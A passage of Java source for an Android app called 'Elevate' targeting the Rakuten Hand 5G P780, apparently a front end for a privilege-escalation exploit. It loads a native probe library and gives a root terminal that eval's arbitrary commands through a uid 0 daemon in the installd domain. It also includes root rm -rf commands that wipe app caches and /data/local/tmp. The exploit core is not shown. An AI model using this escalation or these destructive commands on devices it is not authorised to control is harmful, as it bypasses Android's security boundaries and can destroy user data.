package top.dcmqht.p780ipsec;

import android.app.Activity;
import android.content.ClipData;
import android.content.ClipboardManager;
import android.net.IpSecAlgorithm;
import android.net.IpSecManager;
import android.net.IpSecTransform;
import android.os.Build;
import android.os.Bundle;
import android.view.View;
import android.widget.Button;
import android.widget.EditText;
import android.widget.ImageView;
import android.widget.LinearLayout;
import android.widget.ScrollView;
import android.widget.TextView;

import java.net.InetAddress;
import java.nio.charset.StandardCharsets;
import java.security.SecureRandom;
import java.util.Arrays;

import javax.crypto.Cipher;
import javax.crypto.Mac;
import javax.crypto.spec.SecretKeySpec;

import static top.dcmqht.p780ipsec.ElevateUi.*;

/** Local device information, package management and the interactive session UI. */
public final class MainActivity extends Activity {
    private static final boolean NATIVE_PROBE_AVAILABLE;

    static {
        boolean loaded;
        try {
            System.loadLibrary("sendfile_probe");
            loaded = true;
        } catch (UnsatisfiedLinkError e) {
            loaded = false;
        }
        NATIVE_PROBE_AVAILABLE = loaded;
    }
    private static final byte[] TEST_LOCAL = {127, 0, 0, 1};

    private TextView statusView;
    private ScrollView scrollView;
    private TextView hintView;
    private TextView consoleView;
    private EditText commandInput;
    private Button rootButton;
    private Button runButton;
    private final android.os.Handler ui = new android.os.Handler(android.os.Looper.getMainLooper());

    private String daemonCmd;
    private String daemonSeq;
    private String daemonOut;
    private int seq = 0;
    private java.io.File beatFile;
    private String termCmd, termOut, termDone, termAbort;
    private Thread termThread;
    private int termShown = 0;
    private Button termAbortBtn;
    private final Runnable tick = new Runnable() {
        public void run() {
            refreshStatus();
            ui.postDelayed(this, 2000);
        }
    };
    private boolean daemonAlive() {
        return beatFile != null && beatFile.exists()
                && (System.currentTimeMillis() - beatFile.lastModified()) < 5000;
    }

    @Override
    protected void onResume() {
        super.onResume();
        ui.post(tick);
        if (selectedTab == 2) appsPage.shown();
        android.content.SharedPreferences results = getSharedPreferences("installer", MODE_PRIVATE);
        if (results.contains("status")) {
            int status = results.getInt("status", -1);
            results.edit().remove("status").apply();
            log("系统安装结果 " + status);
        }
    }

    private void showInstallPermission() {
        style.show(new android.app.AlertDialog.Builder(this)
                .setTitle("安装权限未开启")
                .setMessage("此操作需要系统安装权限。浏览应用和查看设备信息可以直接使用。")
                .setNegativeButton("取消", null)
                .setPositiveButton("系统设置", (d, w) -> {
                    try {
                        startActivity(new android.content.Intent(
                                android.provider.Settings.ACTION_MANAGE_UNKNOWN_APP_SOURCES,
                                android.net.Uri.fromParts("package", getPackageName(), null)));
                    } catch (android.content.ActivityNotFoundException | SecurityException e) {
                        android.widget.Toast.makeText(this, "系统未提供此设置入口",
                                android.widget.Toast.LENGTH_SHORT).show();
                    }
                }));
    }

    @Override
    protected void onPause() {
        super.onPause();
        ui.removeCallbacks(tick);
    }

    @Override
    public void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        String base = getFilesDir().getAbsolutePath();
        daemonCmd = base + "/p780_cmd";
        daemonSeq = base + "/p780_seq";
        daemonOut = base + "/p780_out";
        termCmd = base + "/term_cmd";
        termOut = base + "/term_out";
        termDone = base + "/term_done";
        termAbort = base + "/term_abort";
        beatFile = new java.io.File(base, "p780_beat");
        style = new ElevateUi(this);
        buildUi(savedInstanceState);
    }

    @Override
    protected void onSaveInstanceState(Bundle out) {
        super.onSaveInstanceState(out);
        out.putInt("tab", selectedTab);
        appsPage.save(out);
    }

    @Override
    protected void onDestroy() {
        appsPage.close();
        ui.removeCallbacksAndMessages(null);
        if (termThread != null) termThread.interrupt();
        super.onDestroy();
    }

    private ElevateUi style;
    private InstalledAppsPage appsPage;
    private final View[] pages = new View[4];
    private final TextView[] tabs = new TextView[4];
    private int selectedTab;
    private final java.util.ArrayList<String> history = new java.util.ArrayList<>();
    private int historyPos = -1;

    private void buildUi(Bundle state) {
        LinearLayout root = new LinearLayout(this);
        root.setOrientation(LinearLayout.VERTICAL);
        root.setFocusableInTouchMode(true);
        root.setBackgroundColor(C_BG);
        getWindow().setStatusBarColor(C_BG);
        getWindow().setNavigationBarColor(C_CARD);
        getWindow().setSoftInputMode(android.view.WindowManager.LayoutParams.SOFT_INPUT_ADJUST_RESIZE
                | android.view.WindowManager.LayoutParams.SOFT_INPUT_STATE_ALWAYS_HIDDEN);

        android.widget.FrameLayout content = new android.widget.FrameLayout(this);
        root.addView(content, new LinearLayout.LayoutParams(MATCH, 0, 1));
        ScrollView home = new ScrollView(this);
        home.setFillViewport(true);
        home.addView(buildHomePage());
        pages[0] = home;
        pages[1] = buildFeaturesPage();
        pages[2] = appsPage = new InstalledAppsPage(this, style, state);
        pages[3] = buildTerminalPage();
        for (View page : pages) content.addView(page);

        LinearLayout bar = new LinearLayout(this);
        bar.setBackgroundColor(C_CARD);
        bar.setPadding(style.dp(6), style.dp(4), style.dp(6), style.dp(4));
        String[] names = {"首页", "功能", "应用", "终端"};
        for (int i = 0; i < tabs.length; i++) {
            final int index = i;
            Button tab = style.button(names[i]);
            tab.setPadding(style.dp(2), style.dp(4), style.dp(2), style.dp(4));
            tab.setOnClickListener(v -> selectTab(index));
            tabs[i] = tab;
            bar.addView(tab, new LinearLayout.LayoutParams(0, WRAP, 1));
        }
        root.addView(bar);
        setContentView(root);
        int restored = state == null ? 0 : state.getInt("tab");
        selectTab(restored >= 0 && restored < tabs.length ? restored : 0);
    }

    private void selectTab(int index) {
        if (index != selectedTab) hideKeyboard();
        selectedTab = index;
        for (int i = 0; i < pages.length; i++) {
            pages[i].setVisibility(i == index ? View.VISIBLE : View.GONE);
            style.markTab(tabs[i], i == index);
        }
        if (index == 2) appsPage.shown();
    }

    private LinearLayout buildHomePage() {
        LinearLayout page = new LinearLayout(this);
        page.setOrientation(LinearLayout.VERTICAL);
        page.setPadding(style.dp(20), style.dp(16), style.dp(20), style.dp(16));

        LinearLayout header = new LinearLayout(this);
        header.setOrientation(LinearLayout.HORIZONTAL);
        header.setGravity(android.view.Gravity.CENTER_VERTICAL);
        ImageView icon = new ImageView(this);
        icon.setImageResource(R.mipmap.ic_launcher);
        decorative(icon);
        LinearLayout.LayoutParams iconLp = new LinearLayout.LayoutParams(style.dp(46), style.dp(46));
        iconLp.rightMargin = style.dp(13);
        header.addView(icon, iconLp);
        LinearLayout titles = new LinearLayout(this);
        titles.setOrientation(LinearLayout.VERTICAL);
        titles.addView(style.heading("Elevate"));
        titles.addView(style.text("Rakuten Hand 5G · P780", C_DIM, 14, false));
        header.addView(titles, new LinearLayout.LayoutParams(0, WRAP, 1));
        page.addView(header);

        LinearLayout statusCard = new LinearLayout(this);
        statusCard.setOrientation(LinearLayout.HORIZONTAL);
        statusCard.setGravity(android.view.Gravity.CENTER_VERTICAL);
        statusCard.setPadding(style.dp(16), style.dp(14), style.dp(16), style.dp(14));
        android.graphics.drawable.GradientDrawable statusBg =
                new android.graphics.drawable.GradientDrawable();
        statusBg.setColor(C_CARD);
        statusBg.setCornerRadius(style.dp(16));
        statusCard.setBackground(statusBg);

        View dot = new View(this);
        dot.setId(android.R.id.icon1);
        decorative(dot);
        android.graphics.drawable.GradientDrawable dotBg =
                new android.graphics.drawable.GradientDrawable();
        dotBg.setShape(android.graphics.drawable.GradientDrawable.OVAL);
        dotBg.setColor(C_DIM);
        dot.setBackground(dotBg);
        LinearLayout.LayoutParams dotLp = new LinearLayout.LayoutParams(style.dp(10), style.dp(10));
        dotLp.rightMargin = style.dp(12);
        statusCard.addView(dot, dotLp);

        LinearLayout statusTexts = new LinearLayout(this);
        statusTexts.setOrientation(LinearLayout.VERTICAL);
        statusView = style.text("未连接", C_TEXT, 16, true);
        hintView = style.text("可浏览应用和设备信息", C_DIM, 14, false);
        statusTexts.addView(statusView);
        statusTexts.addView(hintView);
        statusCard.addView(statusTexts, new LinearLayout.LayoutParams(0, WRAP, 1));

        Button cleanButton = style.button("清理");
        cleanButton.setContentDescription("清理会话状态");
        cleanButton.setOnClickListener(v -> confirm("清理会话状态？",
                "当前会话会结束，正在使用的操作可能中断。", () -> new Thread(() -> {
            String r = libraryPatched() ? unpatchProbe() : null;
            cleanupState();
            ui.post(() -> {
                log(r != null && r.contains("ROLLBACK COMPLETE")
                        ? "已恢复库并清理状态。" : "已清理状态。");
                refreshStatus();
            });
        }).start()));
        statusCard.addView(cleanButton);

        LinearLayout.LayoutParams statusLp = new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT, LinearLayout.LayoutParams.WRAP_CONTENT);
        statusLp.topMargin = style.dp(18);
        page.addView(statusCard, statusLp);

        rootButton = new Button(this);
        rootButton.setText("获取 Root");
        rootButton.setAllCaps(false);
        rootButton.setTextSize(16);
        rootButton.setTextColor(0xFF04120F);
        android.graphics.drawable.GradientDrawable btn =
                new android.graphics.drawable.GradientDrawable();
        btn.setColor(C_ACCENT);
        btn.setCornerRadius(style.dp(16));
        rootButton.setBackground(btn);
        rootButton.setMinHeight(style.dp(54));
        rootButton.setOnClickListener(v -> {
            if (getPackageManager().canRequestPackageInstalls()) requestRoot();
            else showInstallPermission();
        });
        LinearLayout.LayoutParams btnLp = new LinearLayout.LayoutParams(
                MATCH, WRAP);
        btnLp.topMargin = style.dp(14);
        page.addView(rootButton, btnLp);

        LinearLayout device = style.card();
        TextView deviceHeading = style.text("本机信息", C_TEXT, 16, true);
        deviceHeading.setAccessibilityHeading(true);
        device.addView(deviceHeading);
        device.addView(style.text(Build.MODEL + " · Android " + Build.VERSION.RELEASE,
                C_TEXT, 15, false));
        device.addView(style.text("安全补丁  " + Build.VERSION.SECURITY_PATCH, C_DIM, 14, false));
        LinearLayout.LayoutParams deviceLp = new LinearLayout.LayoutParams(MATCH, WRAP);
        deviceLp.topMargin = style.dp(16);
        page.addView(device, deviceLp);

        LinearLayout cap = style.card();
        cap.setOrientation(LinearLayout.VERTICAL);
        cap.addView(style.text("会话说明", C_TEXT, 16, true));
        cap.addView(style.text("研究设备记录的临时权限为 uid 0，运行于 installd 域，受 SELinux 限制。", C_DIM, 14, false));
        LinearLayout.LayoutParams capLp = new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT, LinearLayout.LayoutParams.WRAP_CONTENT);
        capLp.topMargin = style.dp(16);
        page.addView(cap, capLp);

        return page;
    }

    private LinearLayout buildFeaturesPage() {
        LinearLayout page = new LinearLayout(this);
        page.setOrientation(LinearLayout.VERTICAL);
        page.setBackgroundColor(C_BG);

        ScrollView sv = new ScrollView(this);
        LinearLayout col = new LinearLayout(this);
        col.setOrientation(LinearLayout.VERTICAL);
        col.setPadding(style.dp(20), style.dp(16), style.dp(20), style.dp(24));
        sv.addView(col);
        page.addView(sv, new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT, LinearLayout.LayoutParams.MATCH_PARENT));

        col.addView(style.heading("功能"));

        section(col, "设备信息");
        featureRow(col, "存储概览", "内部存储的总量、已用和可用空间", "查看", this::fStorage);
        featureRow(col, "系统信息", "机型、版本、内核及安全状态", "查看", this::fSysInfo);

        section(col, "会话操作");
        featureRow(col, "会话诊断", "读取当前会话状态", "诊断", this::fDiagnose);
        featureRow(col, "清理应用缓存", "会影响多个应用", "清理", () -> confirm(
                "清理所有应用的缓存？", "应用可能需要重新下载缓存内容。", this::fClearCache));
        featureRow(col, "清理临时文件", "删除共享临时目录中的文件", "清理", () -> confirm(
                "清理临时文件？", "其他工具保存在 /data/local/tmp 的临时文件也可能被删除。", this::fCleanTmp));
        return page;
    }

    private void section(LinearLayout parent, String title) {
        TextView t = style.text(title, C_DIM, 14, true);
        t.setAccessibilityHeading(true);
        t.setLetterSpacing(0.08f);
        LinearLayout.LayoutParams lp = new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.WRAP_CONTENT, LinearLayout.LayoutParams.WRAP_CONTENT);
        lp.topMargin = style.dp(18);
        lp.bottomMargin = style.dp(2);
        parent.addView(t, lp);
    }

    private void featureRow(LinearLayout parent, String title, String desc,
                            String action, Runnable r) {
        LinearLayout c = style.card();
        c.setPadding(style.dp(16), style.dp(12), style.dp(12), style.dp(12));
        LinearLayout row = new LinearLayout(this);
        row.setOrientation(LinearLayout.HORIZONTAL);
        row.setGravity(android.view.Gravity.CENTER_VERTICAL);

        LinearLayout texts = new LinearLayout(this);
        texts.setOrientation(LinearLayout.VERTICAL);
        texts.addView(style.text(title, C_TEXT, 15, true));
        texts.addView(style.text(desc, C_DIM, 14, false));
        row.addView(texts, new LinearLayout.LayoutParams(0,
                LinearLayout.LayoutParams.WRAP_CONTENT, 1f));

        Button b = style.button(action);
        b.setTextColor(C_ACCENT);
        b.setContentDescription(action + "：" + title);
        b.setOnClickListener(v -> r.run());
        LinearLayout.LayoutParams blp = new LinearLayout.LayoutParams(WRAP, WRAP);
        blp.leftMargin = style.dp(10);
        row.addView(b, blp);
        c.addView(row, new LinearLayout.LayoutParams(MATCH, WRAP));

        LinearLayout.LayoutParams lp = new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT, LinearLayout.LayoutParams.WRAP_CONTENT);
        lp.topMargin = style.dp(8);
        parent.addView(c, lp);
    }

    private LinearLayout buildTerminalPage() {
        LinearLayout page = new LinearLayout(this);
        page.setOrientation(LinearLayout.VERTICAL);
        page.setPadding(style.dp(20), style.dp(16), style.dp(20), style.dp(6));

        LinearLayout bar = new LinearLayout(this);
        bar.setOrientation(LinearLayout.HORIZONTAL);
        bar.setGravity(android.view.Gravity.CENTER_VERTICAL);
        bar.addView(style.heading("终端"), new LinearLayout.LayoutParams(0,
                LinearLayout.LayoutParams.WRAP_CONTENT, 1f));
        Button copy = style.button("复制");
        copy.setOnClickListener(v -> copyOutput());
        Button clear = style.button("清屏");
        clear.setOnClickListener(v -> {
            consoleView.setText("");
            history.clear();
            historyPos = -1;
        });
        clear.setContentDescription("清除屏幕和命令历史");
        LinearLayout.LayoutParams smallLp = new LinearLayout.LayoutParams(WRAP, WRAP);
        bar.addView(copy, smallLp);
        LinearLayout.LayoutParams clearLp = new LinearLayout.LayoutParams(WRAP, WRAP);
        clearLp.leftMargin = style.dp(8);
        bar.addView(clear, clearLp);
        page.addView(bar);

        android.widget.HorizontalScrollView chips =
                new android.widget.HorizontalScrollView(this);
        chips.setHorizontalScrollBarEnabled(false);
        LinearLayout chipRow = new LinearLayout(this);
        chipRow.setOrientation(LinearLayout.HORIZONTAL);
        String[] quick = {"id", "df -h /data", "getprop ro.build.version.release"};
        for (String q : quick) {
            TextView chip = style.text(q, C_ACCENT, 14, false);
            chip.setBackground(style.control(C_CARD2));
            chip.setMinimumHeight(style.dp(48));
            chip.setMinimumWidth(style.dp(48));
            chip.setGravity(android.view.Gravity.CENTER);
            chip.setFocusable(true);
            chip.setPadding(style.dp(10), style.dp(4), style.dp(10), style.dp(4));
            chip.setOnClickListener(v -> {
                commandInput.setText(q);
                commandInput.setSelection(q.length());
            });
            LinearLayout.LayoutParams clp = new LinearLayout.LayoutParams(
                    LinearLayout.LayoutParams.WRAP_CONTENT, LinearLayout.LayoutParams.WRAP_CONTENT);
            clp.rightMargin = style.dp(8);
            chipRow.addView(chip, clp);
        }
        chips.addView(chipRow);
        if (getResources().getConfiguration().screenHeightDp < 450) chips.setVisibility(View.GONE);
        page.addView(chips, new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT, LinearLayout.LayoutParams.WRAP_CONTENT));

        consoleView = new TextView(this);
        consoleView.setTextColor(0xFFC7D0DE);
        consoleView.setTextSize(14);
        consoleView.setTypeface(android.graphics.Typeface.MONOSPACE);
        consoleView.setTextIsSelectable(true);
        consoleView.setLineSpacing(style.dp(2), 1f);
        consoleView.setText("$ 等待命令…\n");
        consoleView.setSaveEnabled(false);
        android.graphics.drawable.GradientDrawable cardBg =
                new android.graphics.drawable.GradientDrawable();
        cardBg.setColor(C_CARD);
        cardBg.setCornerRadius(style.dp(16));
        consoleView.setBackground(cardBg);
        consoleView.setPadding(style.dp(16), style.dp(12), style.dp(16), style.dp(12));

        scrollView = new ScrollView(this);
        scrollView.setFillViewport(true);
        scrollView.addView(consoleView);
        LinearLayout.LayoutParams scrollLp = new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT, 0, 1f);
        scrollLp.topMargin = style.dp(8);
        page.addView(scrollView, scrollLp);

        LinearLayout row = new LinearLayout(this);
        row.setOrientation(LinearLayout.HORIZONTAL);
        row.setGravity(android.view.Gravity.CENTER_VERTICAL);
        TextView prompt = style.text("$", C_ACCENT, 15, true);
        prompt.setPadding(style.dp(6), 0, style.dp(6), 0);
        row.addView(prompt);

        commandInput = new EditText(this);
        commandInput.setHint("输入命令，如 id");
        commandInput.setTextColor(C_TEXT);
        commandInput.setHintTextColor(C_DIM);
        commandInput.setTextSize(13);
        commandInput.setTypeface(android.graphics.Typeface.MONOSPACE);
        commandInput.setSingleLine(true);
        android.graphics.drawable.GradientDrawable field =
                new android.graphics.drawable.GradientDrawable();
        field.setColor(C_CARD);
        field.setCornerRadius(style.dp(12));
        commandInput.setBackground(field);
        commandInput.setPadding(style.dp(12), style.dp(9), style.dp(12), style.dp(9));
        commandInput.setImportantForAutofill(View.IMPORTANT_FOR_AUTOFILL_NO);
        commandInput.setSaveEnabled(false);
        commandInput.setMinHeight(style.dp(48));
        commandInput.setImeOptions(android.view.inputmethod.EditorInfo.IME_ACTION_SEND
                | android.view.inputmethod.EditorInfo.IME_FLAG_NO_PERSONALIZED_LEARNING);
        commandInput.setOnEditorActionListener((v, actionId, event) -> {
            boolean enter = event != null
                    && event.getKeyCode() == android.view.KeyEvent.KEYCODE_ENTER
                    && event.getAction() == android.view.KeyEvent.ACTION_DOWN;
            if (actionId == android.view.inputmethod.EditorInfo.IME_ACTION_SEND || enter) {
                hideKeyboard();
                submitTerm();
                return true;
            }
            return false;
        });
        row.addView(commandInput, new LinearLayout.LayoutParams(0,
                LinearLayout.LayoutParams.WRAP_CONTENT, 1f));

        LinearLayout controls = row;
        android.content.res.Configuration config = getResources().getConfiguration();
        if (config.screenWidthDp < 400 || config.fontScale > 1.2f) {
            page.addView(row, new LinearLayout.LayoutParams(MATCH, WRAP));
            controls = new LinearLayout(this);
            controls.setGravity(android.view.Gravity.END | android.view.Gravity.CENTER_VERTICAL);
        }
        Button up = style.button("↑");
        up.setContentDescription("上一条历史命令");
        up.setOnClickListener(v -> recall(-1));
        Button down = style.button("↓");
        down.setContentDescription("下一条历史命令");
        down.setOnClickListener(v -> recall(1));
        LinearLayout.LayoutParams arrowLp = new LinearLayout.LayoutParams(style.dp(48), WRAP);
        arrowLp.leftMargin = style.dp(6);
        controls.addView(up, arrowLp);
        controls.addView(down, new LinearLayout.LayoutParams(style.dp(48), WRAP));

        runButton = style.button("发送");
        runButton.setTextColor(0xFF04120F);
        android.graphics.drawable.GradientDrawable sendBg =
                new android.graphics.drawable.GradientDrawable();
        sendBg.setColor(C_ACCENT);
        sendBg.setCornerRadius(style.dp(12));
        runButton.setBackground(sendBg);
        runButton.setOnClickListener(v -> submitTerm());
        LinearLayout.LayoutParams sendLp = new LinearLayout.LayoutParams(WRAP, WRAP);
        sendLp.leftMargin = style.dp(8);
        controls.addView(runButton, sendLp);

        termAbortBtn = style.button("中断");
        termAbortBtn.setTextColor(0xFFE38B8B);
        termAbortBtn.setTextSize(14);
        termAbortBtn.setVisibility(View.GONE);
        termAbortBtn.setOnClickListener(v -> {
            writeText(termAbort, "1\n");
            appendTerm("\n(正在中断…)\n");
        });
        LinearLayout.LayoutParams abortLp = new LinearLayout.LayoutParams(WRAP, WRAP);
        abortLp.leftMargin = style.dp(6);
        controls.addView(termAbortBtn, abortLp);

        LinearLayout.LayoutParams rowLp = new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT, LinearLayout.LayoutParams.WRAP_CONTENT);
        rowLp.topMargin = style.dp(6);
        page.addView(controls, rowLp);
        return page;
    }

    private void copyOutput() {
        try {
            ClipboardManager cm = (ClipboardManager)
                    getSystemService(CLIPBOARD_SERVICE);
            ClipData clip = ClipData.newPlainText("Elevate", consoleView.getText().toString());
            android.os.PersistableBundle hints = new android.os.PersistableBundle();
            hints.putBoolean("android.content.extra.IS_SENSITIVE", true);
            clip.getDescription().setExtras(hints);
            if (cm == null) return;
            cm.setPrimaryClip(clip);
            android.widget.Toast.makeText(this, "已复制", android.widget.Toast.LENGTH_SHORT).show();
        } catch (RuntimeException e) {
            android.widget.Toast.makeText(this, "无法复制到系统剪贴板", android.widget.Toast.LENGTH_SHORT).show();
        }
    }

    private void appendTerm(String s) {
        consoleView.append(s);
        if (scrollView != null) {
            scrollView.post(() -> scrollView.fullScroll(View.FOCUS_DOWN));
        }
    }

    private void setTermRunning(boolean running) {
        if (runButton != null) {
            runButton.setText(running ? "运行中" : "发送");
            runButton.setEnabled(!running);
        }
        if (termAbortBtn != null) {
            termAbortBtn.setVisibility(running ? View.VISIBLE : View.GONE);
        }
    }

    private void submitTerm() {
        String cmd = commandInput.getText().toString().trim();
        if (cmd.isEmpty()) {
            return;
        }
        if (history.size() == 64) history.remove(0);
        history.add(cmd);
        historyPos = history.size();
        commandInput.setText("");
        hideKeyboard();
        termRun(cmd);
    }

    private void termRun(String cmd) {
        if (!daemonAlive()) {
            appendTerm("(未连接：请先在首页获取 Root)\n");
            return;
        }
        if (termThread != null && termThread.isAlive()) {
            appendTerm("(上一条仍在运行，可先中断)\n");
            return;
        }
        ensureTermScript();
        try {
            writeText(termCmd, cmd + "\n");
        } catch (Throwable t) {
            appendTerm("(写入命令失败)\n");
            return;
        }
        new java.io.File(termDone).delete();
        new java.io.File(termAbort).delete();
        termShown = 0;
        appendTerm("$ " + cmd + "\n");
        writeText(daemonCmd, "sh /data/local/tmp/term.sh\n");
        seq++;
        writeText(daemonSeq, String.valueOf(seq) + "\n");
        setTermRunning(true);
        termThread = new Thread(() -> {
            long end = System.currentTimeMillis() + 600000;
            while (System.currentTimeMillis() < end) {
                try {
                    Thread.sleep(150);
                } catch (InterruptedException stopped) {
                    return;
                }
                String t = readText(termOut);
                if (t != null && t.length() > termShown) {
                    final String delta = t.substring(termShown);
                    termShown = t.length();
                    ui.post(() -> appendTerm(delta));
                }
                if (new java.io.File(termDone).exists()) {
                    String fin = readText(termOut);
                    if (fin != null && fin.length() > termShown) {
                        final String delta = fin.substring(termShown);
                        termShown = fin.length();
                        ui.post(() -> appendTerm(delta));
                    }
                    new java.io.File(termDone).delete();
                    break;
                }
                if (!daemonAlive()) {
                    ui.post(() -> appendTerm("\n(会话已断开)\n"));
                    break;
                }
            }
            ui.post(() -> setTermRunning(false));
        }, "p780-term");
        termThread.start();
    }

    private void ensureTermScript() {
        String base = getFilesDir().getAbsolutePath();
        String script = "#!/system/bin/sh\n"
                + "D=" + base + "\n"
                + "C=$D/term_cmd\nO=$D/term_out\nK=$D/term_done\nA=$D/term_abort\n"
                + ": > $O\nrm -f $A $K\n"
                + "M=$(cat $C)\n"
                + "( eval \"$M\" ) > $O 2>&1 &\n"
                + "P=$!\n"
                + "while kill -0 $P 2>/dev/null; do\n"
                + "  if [ -f $A ]; then kill -9 $P 2>/dev/null; echo \"[已中断]\" >> $O; break; fi\n"
                + "  sleep 0.2\n"
                + "done\n"
                + "wait $P 2>/dev/null\n"
                + "E=$?\n"
                + "echo \"__EXIT $E\" >> $O\n"
                + "echo ok > $K\n";
        try {
            writeText(new java.io.File(getFilesDir(), "term.sh").getAbsolutePath(), script);
        } catch (Throwable t) {
            return;
        }
        rootExec("cp " + base + "/term.sh /data/local/tmp/term.sh; chmod 755 /data/local/tmp/term.sh",
                8000);
    }

    private void recall(int dir) {
        if (history.isEmpty()) {
            return;
        }
        if (historyPos < 0) {
            historyPos = history.size();
        }
        historyPos += dir;
        if (historyPos < 0) {
            historyPos = 0;
        }
        if (historyPos > history.size()) {
            historyPos = history.size();
        }
        commandInput.setText(historyPos == history.size() ? "" : history.get(historyPos));
        commandInput.setSelection(commandInput.getText().length());
    }

    private void hideKeyboard() {
        try {
            android.view.inputmethod.InputMethodManager imm =
                    (android.view.inputmethod.InputMethodManager)
                            getSystemService(INPUT_METHOD_SERVICE);
            if (imm != null && commandInput != null) {
                imm.hideSoftInputFromWindow(commandInput.getWindowToken(), 0);
            }
        } catch (Throwable ignored) {
        }
    }

    private void showText(String title, String body) {
        showText(title, body, null);
    }

    private void showText(String title, String body, android.content.Intent storageSettings) {
        if (isFinishing() || isDestroyed()) return;
        TextView tv = new TextView(this);
        tv.setTextColor(C_TEXT);
        tv.setBackgroundColor(C_CARD);
        tv.setText(body == null || body.isEmpty() ? "(无输出)" : body);
        tv.setTextSize(15);
        tv.setTypeface(android.graphics.Typeface.MONOSPACE);
        tv.setTextIsSelectable(true);
        tv.setPadding(style.dp(16), style.dp(12), style.dp(16), style.dp(12));
        ScrollView sv = new ScrollView(this);
        sv.addView(tv);
        android.app.AlertDialog.Builder dialog = new android.app.AlertDialog.Builder(this)
                .setTitle(title).setView(sv).setPositiveButton("关闭", null);
        if (storageSettings != null && storageSettings.resolveActivity(getPackageManager()) != null) {
            dialog.setNeutralButton("系统存储设置", (d, w) -> {
                try {
                    startActivity(storageSettings);
                } catch (android.content.ActivityNotFoundException | SecurityException e) {
                    android.widget.Toast.makeText(this, "系统未提供此操作", android.widget.Toast.LENGTH_SHORT).show();
                }
            });
        }
        style.show(dialog);
    }

    private void confirm(String title, String message, Runnable action) {
        style.show(new android.app.AlertDialog.Builder(this).setTitle(title).setMessage(message)
                .setNegativeButton("取消", null)
                .setPositiveButton("确认清理", (dialog, which) -> action.run()));
    }

    private String rootExec(String cmd, int timeoutMs) {
        if (!daemonAlive()) {
            return "(未连接：请先在首页获取 Root 并完成一次安装确认)";
        }
        writeText(daemonCmd, cmd + "\n");
        seq++;
        writeText(daemonSeq, String.valueOf(seq) + "\n");
        long end = System.currentTimeMillis() + timeoutMs;
        while (System.currentTimeMillis() < end) {
            try {
                Thread.sleep(120);
            } catch (InterruptedException ignored) {
            }
            String t = readText(daemonOut);
            if (t != null && t.contains("SEQ " + seq + " END")) {
                return t.replace("SEQ " + seq + " END", "").trim();
            }
        }
        return "(超时)";
    }

    private void runFeature(String title, String cmd, int timeoutMs) {
        new Thread(() -> {
            String out = rootExec(cmd, timeoutMs);
            ui.post(() -> showText(title, out));
        }).start();
    }

    private String size(long bytes) {
        return android.text.format.Formatter.formatFileSize(this, bytes);
    }

    private void fStorage() {
        try {
            android.os.StatFs stats = new android.os.StatFs(getFilesDir().getAbsolutePath());
            showText("内部存储", "总容量  " + size(stats.getTotalBytes())
                    + "\n已使用  " + size(stats.getTotalBytes() - stats.getFreeBytes())
                    + "\n应用可用  " + size(stats.getAvailableBytes()),
                    new android.content.Intent(android.provider.Settings.ACTION_INTERNAL_STORAGE_SETTINGS));
        } catch (IllegalArgumentException e) {
            showText("内部存储", "系统暂时无法读取存储容量。");
        }
    }

    private void fClearCache() {
        runFeature("清理缓存",
                "B=$(du -sm /data/data/*/cache 2>/dev/null | awk '{s+=$1} END {print s+0}'); "
                        + "for d in /data/data/*/cache; do rm -rf \"$d\"/* 2>/dev/null; done; "
                        + "A=$(du -sm /data/data/*/cache 2>/dev/null | awk '{s+=$1} END {print s+0}'); "
                        + "echo \"cache: ${B} MB -> ${A} MB\"; df -h /data | tail -1",
                30000);
    }

    private void fCleanTmp() {
        runFeature("清理临时文件",
                "rm -rf /data/local/tmp/* 2>/dev/null; df -h /data | tail -1", 15000);
    }

    private boolean readingSystemInfo;

    private void fSysInfo() {
        if (readingSystemInfo) return;
        readingSystemInfo = true;
        new Thread(() -> {
            String body = "设备  " + Build.MANUFACTURER + " " + Build.MODEL
                    + "\nAndroid  " + Build.VERSION.RELEASE + "（API " + Build.VERSION.SDK_INT + "）"
                    + "\n安全补丁  " + Build.VERSION.SECURITY_PATCH + "\n系统版本  " + Build.DISPLAY
                    + "\n内核  " + System.getProperty("os.version", "未知")
                    + "\n启动锁状态（系统报告值）  " + systemValue("/system/bin/getprop", "ro.boot.flash.locked")
                    + "\n验证启动  " + systemValue("/system/bin/getprop", "ro.boot.verifiedbootstate")
                    + "\nSELinux  " + systemValue("/system/bin/getenforce");
            ui.post(() -> {
                readingSystemInfo = false;
                if (selectedTab == 1) showText("系统信息", body);
            });
        }, "elevate-device-info").start();
    }

    /** Read a single status line with the app's own permissions. */
    private static String systemValue(String... command) {
        Process process = null;
        try {
            process = new ProcessBuilder(command).start();
            if (process.waitFor(1, java.util.concurrent.TimeUnit.SECONDS) && process.exitValue() == 0) {
                try (java.io.BufferedReader reader = new java.io.BufferedReader(
                        new java.io.InputStreamReader(process.getInputStream(), StandardCharsets.UTF_8))) {
                    String line = reader.readLine();
                    if (line != null && !line.trim().isEmpty()) return line.trim();
                }
            }
        } catch (java.io.IOException | SecurityException ignored) {
            // Some Android builds do not expose these values to ordinary applications.
        } catch (InterruptedException stopped) {
            Thread.currentThread().interrupt();
        } finally {
            if (process != null) process.destroy();
        }
        return "系统未提供";
    }

    private void fDiagnose() {
        runFeature("root 会话诊断",
                "id; getenforce; echo; ls -l /data/local/tmp | head; echo; cat /proc/uptime",
                15000);
    }

    private String readText(String path) {
        try {
            byte[] all = java.nio.file.Files.readAllBytes(java.nio.file.Paths.get(path));
            return new String(all, java.nio.charset.StandardCharsets.UTF_8);
        } catch (Exception e) {
            return null;
        }
    }

    private void writeText(String path, String text) {
        try (java.io.FileOutputStream out = new java.io.FileOutputStream(path)) {
            out.write(text.getBytes(java.nio.charset.StandardCharsets.UTF_8));
        } catch (Exception ignored) {
        }
    }

    private void refreshStatus() {
        boolean ready = daemonAlive() || (termThread != null && termThread.isAlive());
        if (statusView != null) {
            statusView.setText(ready ? "\u5df2\u8fde\u63a5 \u00b7 uid 0" : "\u672a\u8fde\u63a5");
            if (hintView != null) {
